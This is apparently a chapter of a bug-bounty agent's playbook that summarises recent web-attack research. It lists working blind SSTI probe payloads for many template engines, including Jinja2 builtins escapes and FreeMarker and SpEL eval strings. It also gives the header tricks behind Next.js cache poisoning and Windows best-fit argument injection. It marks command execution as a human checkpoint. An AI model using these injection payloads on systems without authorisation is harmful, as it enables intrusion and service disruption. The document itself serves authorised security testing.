# 13 — Researchers' playbook (distilled from primary write-ups, read 2026-12)

## vladko312 — "Successful Errors" (PortSwigger Top 10 2025 #1), implemented in SSTImap ≥ 1.3.0
Two new BLIND techniques for code injection and SSTI where nothing is reflected:
- **Error-based:** put the value inside an expression whose ERROR message echoes it. Generic detector: `(1/0).zxy.zxy` —
  the error text names the language/engine.
- **Boolean error-based:** a condition that errors only when false → true/false = two different responses (status/length).
  Always send an ok/error PAIR, twice (two different pairs) — a matching pattern is proof without any delay or callback.
Detection pairs (safe — arithmetic/string logic only, no commands):
| target | ok | error |
|---|---|---|
| generic | `(3*4/2)` | `3*)2(/4` |
| Python | `1 / ('a'.join('bc') == 'bac')` | `1 / ('a'.join('bc') == 'abc')` |
| Jinja2 | `{{ 1 / (not not cycler.__init__.__globals__.__builtins__.eval("'a'.join('bc') == 'bac'")) }}` | same with `'abc'` |
| PHP | `1 / ('2' + '3' == 5)` | `1 / ('2' + '5' == 3)` |
| SpEL | `T(java.lang.Integer).valueOf('1')/((1000000000+1000000000==2000000000)?1:0)+""` | `…+2000000000==1000000000…` |
| FreeMarker | `${1/((1.0 == 1.0)?string('1','0')?eval)}` | `${1/((1.0 == 0.1)?string('1','0')?eval)}` |
| Velocity | `#if(false)#include("Y:/A:/true")#end` | `#if(true)#include("Y:/A:/false")#end` |
| Ruby | `1/(((2 + 3).to_s == '5')&&1||0)` | `1/(((2 + 5).to_s == '3')&&1||0)` |
| NodeJS | `[""][0 + !(typeof(1) + 2 == "number2")]["length"]` | `[""][0 + !(typeof(2) + 1 == "number2")]["length"]` |
| Elixir | `1/((String.length("2") == 1)&&1||0)` | `1/((String.length("1") == 2)&&1||0)` |
Error-based echo (proves evaluation by echoing arithmetic): Jinja2 `{{ cycler.__init__.__globals__.__builtins__.getattr("", "x" + cycler.__init__.__globals__.__builtins__.eval("7*7")) }}`
→ error mentions `x49`; Twig ≥1.41 `{{[0]|map(["xx", 7*7]|join)}}`; FreeMarker `${("xx"+7*7)?new()}`; SpEL
`T(java.lang.Integer).valueOf("x"+(7*7))`; Ruby `File.read("Y:/A:/"+(7*7).to_s)`; Node `""["x"][(7*7).toString()]`.
These are arithmetic-only rungs of the proof ladder (chapter 08). The command variants in the research (`popen("id")` etc.)
are the CHECKPOINT step — never run without the human. **`bin/ssti-probe --blind` runs the echo + boolean pairs above
automatically** (tested: finds blind Jinja2 by boolean pairs, echoes `x<product>` from verbose errors, no false positive on a
WAF that 403s every brace). `bin/rce-gadgets ssti <engine>` + SSTImap carry the full set.

## Piotr Bazydło / watchTowr — SOAPwn (Top 10 2025 #5)
.NET Framework `HttpWebClientProtocol` (SOAP client proxies) accepts non-HTTP URLs; apps that let users supply a WSDL / service
URL can be driven into file writes → RCE across several products. Tell: .NET apps importing WSDL or calling "web service"
URLs you control (integration settings). Canary the WSDL URL first; anything writing files = CHECKPOINT.

## Orange Tsai — Apache Confusion Attacks (Top 10 2024 #1) & WorstFit (2024 #4)
- Confusion: Apache modules disagree on what `r->filename`/path means → ACL bypass, DocumentRoot escape, handler confusion
  (source disclosure → RCE in some setups). Check Apache versions before 2.4.60 and unusual RewriteRules.
- WorstFit: Windows "best-fit" ANSI conversion turns fullwidth/Unicode chars into `"`, `\`, `/`, `-` → argument injection
  into command lines (PHP-CGI CVE-2024-4577 class), path traversal. Windows targets + any Unicode in args/paths → test the
  best-fit equivalents (worst.fit/mapping).

## Paul Gerste (Sonar) — SQL protocol smuggling (2024 #2) and Sonar/Ambionics style
Bugs live in protocol/encoding layers below the app (length overflows in DB wire protocols). For bug bounty: note DB drivers
and versions in recon; the lesson is "look below the framework".

## zhero (Rachid Allam) — Next.js internals (2025 #7)
Internal headers trusted from outside: `x-now-route-matches` + `__nextDataReq=1` (CVE-2024-46982, Next.js 13.5.1–14.2.9,
Pages Router, non-dynamic SSR route, self-hosted) poison Next's INTERNAL cache → DoS or stored XSS (reflected pageProps served
as text/html). Earlier: `x-middleware-prefetch`, `x-invoke-status`. Cache poisoning hits all users — only detect (Cache-Control
flips from `private, no-cache…` to `s-maxage=1, stale-while-revalidate`) on an unimportant route with no `Accept-Encoding`, or
hand to the human. Lead → xss-agent / human.
